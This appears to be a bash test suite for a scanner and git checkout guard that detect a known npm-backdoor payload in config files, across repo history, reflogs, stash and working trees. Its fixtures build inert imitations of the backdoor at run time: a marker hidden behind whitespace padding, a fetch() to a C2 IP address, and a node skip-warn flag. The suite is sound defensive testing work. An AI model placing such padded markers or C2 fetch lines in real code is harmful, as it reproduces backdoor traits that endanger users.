#!/usr/bin/env bash
# tests/run.sh: tests for repo/scan-repo.sh and the checkout guard, using throw-away fixture
# repos in a temp folder. Needs only bash, git, perl and POSIX tools; npm is used for one
# extra check when it is installed (offline, nothing is fetched). Run: bash tests/run.sh
#
# Payload strings are put together at run time so this file never matches a scanner.

set -u
ROOT=$(cd "$(dirname "$0")/.." && pwd)
S="$ROOT/repo/scan-repo.sh"
I="$ROOT/repo/install-checkout-guard.sh"
TMP=$(mktemp -d)
trap 'rm -rf "$TMP"' EXIT

# Isolate git and the cache from the user's own setup.
export HOME="$TMP/home" GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_GLOBAL="$TMP/gitconfig"
export STAYCLEAN_CACHE_DIR="$TMP/cache"
mkdir -p "$HOME"
git config --global user.name test; git config --global user.email test@example.invalid
git config --global init.defaultBranch main; git config --global advice.detachedHead false

pass=0 fail=0 out="" code=0
ok() { pass=$((pass + 1)); echo "ok   $1"; }
no() { fail=$((fail + 1)); echo "FAIL $1"; [ -n "${2:-}" ] && printf '%s\n' "$2" | sed 's/^/     | /'; }
scan() { out=$(bash "$S" "$@" 2>&1); code=$?; }
want_code() { if [ "$code" = "$1" ]; then ok "$2"; else no "$2 (exit $code, want $1)" "$out"; fi; }
want() { if printf '%s\n' "$out" | grep -qE -- "$1"; then ok "$2"; else no "$2 (missing /$1/)" "$out"; fi; }
want_not() { if printf '%s\n' "$out" | grep -qE -- "$1"; then no "$2 (unexpected /$1/)" "$out"; else ok "$2"; fi; }

repo() { git init -q "$TMP/$1" && echo "$TMP/$1"; }
commit() { git -C "$1" add -A && git -C "$1" commit -qm "$2" && git -C "$1" rev-parse --short=10 HEAD; }
blob() { git -C "$1" hash-object "$1/$2"; }
payload() { printf 'module.exports = {};'; printf '%400s' ''; printf "global.o='8%s1';run()\n" '-'; }
C2IP="181.214.""149.148"

echo "== scan-repo.sh"

# 1. Clean repo.
r=$(repo clean); echo 'module.exports = {}' > "$r/babel.config.js"; commit "$r" init >/dev/null
scan "$r"; want_code 0 "clean repo exits 0"; want '^RESULT   no payload found' "clean repo RESULT"; want_not '^HISTORY' "clean repo has no HISTORY"

# 2. Payload added, then removed: dormant in history, does not block.
r=$(repo dormant)
echo '{"name":"t","version":"1.0.0","scripts":{"build":"echo BUILD-RAN"}}' > "$r/package.json"
echo 'module.exports = {}' > "$r/postcss.config.js"; c1=$(commit "$r" clean)
payload > "$r/postcss.config.js"; pb=$(blob "$r" postcss.config.js); c2=$(commit "$r" "add payload")
echo 'module.exports = {}' > "$r/postcss.config.js"; c3=$(commit "$r" "remove payload")
scan "$r"; want_code 0 "dormant payload does not block"
want "^HISTORY  dormant in history: postcss.config.js \(blob $pb; marker global.o, 300\+ space padding\): added in $c2 \([0-9-]+\), removed in $c3 " "HISTORY line names blob, added-in and removed-in commits"
want "in the history of 1 ref\(s\): main" "HISTORY line names the refs that hold it"
want 'dormant in old history' "RESULT mentions dormant history"
want_not "^PAYLOAD" "dormant payload is not a PAYLOAD line"
want_not "8-1" "output never prints the marker string itself"
scan --fail-on-history "$r"; want_code 2 "--fail-on-history exits 2"
scan --no-history "$r"; want_code 0 "--no-history exits 0"; want_not '^HISTORY' "--no-history skips history"
DORMANT_REPO=$r DORMANT_BLOB=$pb C1=$c1 C2=$c2

# 3. Cache: second run reads nothing new and still reports the hit.
scan "$r"; want 'history: [0-9]+ file versions reachable, [1-9][0-9]* already clean in the cache, 1 read' "second run reads only the hit blob"
want "^HISTORY  dormant in history: postcss.config.js \(blob $pb" "hit still reported with a warm cache"
scan --no-cache "$r"; want ' 0 already clean in the cache' "--no-cache reads everything"

# 4. Payload at a tip still blocks.
r=$(repo tip); payload > "$r/jest.config.js"; commit "$r" bad >/dev/null
scan "$r"; want_code 1 "payload at tip exits 1"; want '^PAYLOAD  (marker|300\+ space padding) in refs/heads/main:jest.config.js' "tip PAYLOAD line"
want_not '^HISTORY' "tip payload is not reported as dormant"
scan --history-only "$r"; want_code 1 "--history-only still blocks on a tip hit"

# 5. Only reachable from the reflog (branch deleted).
r=$(repo reflog); echo 'x' > "$r/a.txt"; commit "$r" init >/dev/null
git -C "$r" switch -qc tmp; payload > "$r/next.config.js"; commit "$r" bad >/dev/null
git -C "$r" switch -q main; git -C "$r" branch -qD tmp
scan "$r"; want_code 0 "reflog-only payload does not block"; want 'HISTORY  dormant in history: next.config.js .*reachable only from reflogs or the stash' "reflog-only payload found"

# 6. C2 IP and skip-warn in history: code files only.
r=$(repo c2); echo "fetch('http://$C2IP/x')" > "$r/loader.js"; echo "see $C2IP" > "$r/NOTES.md"; commit "$r" add >/dev/null
printf 'node --skip%s x\n' warn > "$r/run.json"; commit "$r" add2 >/dev/null
git -C "$r" rm -q loader.js run.json; commit "$r" rm >/dev/null
scan "$r"; want_code 0 "C2 IP only in history does not block"
want 'HISTORY  dormant in history: loader.js .*C2 IP 181.214.x' "C2 IP in a code file in history"
want 'HISTORY  dormant in history: run.json .*skip-warn flag' "skip-warn flag in history"
want_not 'NOTES.md' "C2 IP in a doc file is not flagged"
want_not "$C2IP" "output never prints the full IP"

# 7. C2 IP at a tip blocks.
r=$(repo c2tip); echo "fetch('http://$C2IP/x')" > "$r/loader.js"; commit "$r" add >/dev/null
scan "$r"; want_code 1 "C2 IP at tip exits 1"; want '^PAYLOAD  C2 IP 181.214.x in refs/heads/main:loader.js' "C2 IP tip PAYLOAD line"

# 8. Docs: padding in a doc is ignored, a marker in a doc is still reported.
r=$(repo docs); { printf '| a'; printf '%400s' ''; echo '|'; } > "$r/README.md"; commit "$r" table >/dev/null
printf "notes: global.o='8%s\n" '-' > "$r/SECURITY.md"; commit "$r" notes >/dev/null
git -C "$r" rm -q README.md SECURITY.md; commit "$r" rm >/dev/null
scan "$r"; want_not 'README.md' "padding in a Markdown table is ignored"; want 'HISTORY  dormant in history: SECURITY.md .*marker global.o' "marker in a doc in history is reported"

# 9. Stash tip still blocks (unchanged behaviour).
r=$(repo stash); echo 'x' > "$r/a.js"; commit "$r" init >/dev/null
payload > "$r/a.js"; git -C "$r" stash -q
scan "$r"; want_code 1 "payload in the stash exits 1"; want '^PAYLOAD .*refs/stash' "stash PAYLOAD line"

# 10. Allowlist by blob id: tip, working tree and history.
r=$(repo allow); payload > "$r/no-cycle.js"; ab=$(blob "$r" no-cycle.js); commit "$r" add >/dev/null
STAYCLEAN_ALLOW_BLOBS=$ab scan "$r"; want_code 0 "allowlisted blob does not block"
want "^NOTE     allowlisted known false positive \(blob ${ab:0:12}\): refs/heads/main:no-cycle.js" "allowlisted tip note"
want "^NOTE     allowlisted known false positive \(blob ${ab:0:12}\): working tree ./no-cycle.js" "allowlisted working-tree note"
git -C "$r" rm -q no-cycle.js; commit "$r" rm >/dev/null
STAYCLEAN_ALLOW_BLOBS=$ab scan "$r"; want_not '^HISTORY' "allowlisted blob is not reported in history"
grep -q 1451dc1a47687bdb1277017bc60293ad1292f0d8 "$S" && grep -q 04e0d6f12bec53c8e1c96f5367a42e5059eb7b5e "$S" && ok "eslint-plugin-import 2.32.0 ids are allowlisted" || no "eslint-plugin-import ids missing"

# 11. Working tree only (untracked file).
r=$(repo wt); echo x > "$r/a.txt"; commit "$r" init >/dev/null; payload > "$r/vite.config.js"
scan "$r"; want_code 1 "untracked payload exits 1"; want '^PAYLOAD  (marker|300\+ space padding) in working tree ./vite.config.js' "working-tree PAYLOAD line"

# 12. Usage.
scan; want_code 64 "no args exits 64"; scan --bogus "$TMP"; want_code 64 "unknown option exits 64"

echo "== checkout guard"
r=$DORMANT_REPO
hook_out() { out=$( (cd "$1" && shift && "$@") 2>&1 ); code=$?; }
armed() { grep -qs 'stayclean-guard' "$1/.npmrc"; }

printf 'registry=https://registry.npmjs.org/' > "$r/.npmrc"   # user's own untracked file, no newline
out=$(bash "$I" "$r" 2>&1); code=$?
want_code 0 "installer exits 0"; want 'guard installed; 1 blob id' "installer records the repo's dormant blob"
[ -x "$r/.git/hooks/post-checkout" ] && ok "hook installed" || no "hook not installed"
grep -q "$DORMANT_BLOB" "$r/.git/stayclean/payload-blobs" && ok "blob list holds the fixture blob" || no "blob list"
armed "$r" && no "guard armed on a clean checkout" || ok "clean checkout is not armed"

hook_out "$r" git checkout -q "$C2"
want 'STAYCLEAN: KNOWN NPM-BACKDOOR PAYLOAD' "checkout of the old commit warns"; want "postcss.config.js  \(blob ${DORMANT_BLOB:0:12}\)" "warning names the file and blob"
want 'npm scripts blocked for this worktree: yes' "warning says npm is blocked"
armed "$r" && ok ".npmrc armed" || no ".npmrc not armed"
head -1 "$r/.npmrc" | grep -qx 'registry=https://registry.npmjs.org/' && ok "user's .npmrc line kept intact" || no "user's .npmrc damaged" "$(cat "$r/.npmrc")"
rs=$(sed -n 's/^script-shell=//p' "$r/.npmrc"); "$rs" -c 'echo RAN' >/dev/null 2>&1 && no "refuse script ran the command" || ok "refuse script refuses"
if command -v npm >/dev/null 2>&1; then
  hook_out "$r" env npm_config_update_notifier=false npm_config_offline=true npm run build
  if [ "$code" != 0 ] && ! printf '%s\n' "$out" | grep -qx BUILD-RAN; then ok "npm run build is refused"; else no "npm run build was not refused" "$out"; fi
else
  echo "skip npm run check (npm not installed)"
fi

hook_out "$r" git checkout -q main
want_not 'STAYCLEAN' "checkout back to main is quiet"
armed "$r" && no "still armed after checkout of main" "$(cat "$r/.npmrc")" || ok "block lifted on main"
[ "$(cat "$r/.npmrc")" = "registry=https://registry.npmjs.org/" ] && ok "user's .npmrc restored" || no "user's .npmrc not restored" "$(cat "$r/.npmrc")"
[ -d "$r/.git/stayclean-guard" ] && no "state dir left behind" || ok "state dir removed"
rm -f "$r/.npmrc"

hook_out "$r" git checkout -q "$C2" -- postcss.config.js
want 'STAYCLEAN: KNOWN' "file checkout of the payload warns"; armed "$r" && ok "file checkout arms" || no "file checkout did not arm"
git -C "$r" checkout -q HEAD -- postcss.config.js 2>/dev/null; hook_out "$r" git checkout -q main
[ -f "$r/.npmrc" ] && no ".npmrc we created was not removed" "$(cat "$r/.npmrc")" || ok ".npmrc we created is removed again"

hook_out "$r" git worktree add -q "$TMP/old-wt" "$C2"
want 'STAYCLEAN: KNOWN' "git worktree add of the old commit warns"; armed "$TMP/old-wt" && ok "new worktree armed" || no "new worktree not armed"
armed "$r" && no "main worktree armed by the other one" || ok "main worktree not affected"
out=$(bash "$I" --status "$r" 2>&1); want "ARMED: .*old-wt" "--status lists the armed worktree"

hook_out "$r" git bisect start main "$C1"
want 'STAYCLEAN: KNOWN' "bisect step onto the old commit warns"
hook_out "$r" git bisect reset; armed "$r" && no "still armed after bisect reset" || ok "bisect reset lifts the block"

out=$(bash "$I" --uninstall "$r" 2>&1)
[ -e "$r/.git/hooks/post-checkout" ] && no "hook left after --uninstall" || ok "--uninstall removes the hook"
[ -e "$r/.git/stayclean/payload-blobs" ] && no "blob list left after --uninstall" || ok "--uninstall removes the blob list"
armed "$TMP/old-wt" && no "--uninstall left a worktree armed" || ok "--uninstall disarms every worktree"

r=$(repo foreign); echo x > "$r/a"; commit "$r" init >/dev/null; printf '#!/bin/sh\necho mine\n' > "$r/.git/hooks/post-checkout"
out=$(bash "$I" --no-scan "$r" 2>&1); code=$?; want_code 1 "installer refuses a foreign hook"
grep -q mine "$r/.git/hooks/post-checkout" && ok "foreign hook untouched" || no "foreign hook replaced"
git -C "$r" config core.hooksPath .husky; rm "$r/.git/hooks/post-checkout"
out=$(bash "$I" --no-scan "$r" 2>&1); code=$?; want_code 1 "installer skips core.hooksPath repos"

r=$(repo builtin); printf '%s\n' "x" > "$r/a"; commit "$r" init >/dev/null
out=$(bash "$I" --no-scan "$r" 2>&1); want 'built-in blob list only' "--no-scan install"
grep -q 95fe6db408adea5b66aeeea40d54d89af8036fa0 "$r/.git/hooks/post-checkout" && grep -q 8e841b24dc11ca65d860c7f57f46f4c4211fb096 "$r/.git/hooks/post-checkout" && ok "hook carries the built-in payload ids" || no "built-in ids missing"

echo
echo "$pass passed, $fail failed"
[ $fail = 0 ]
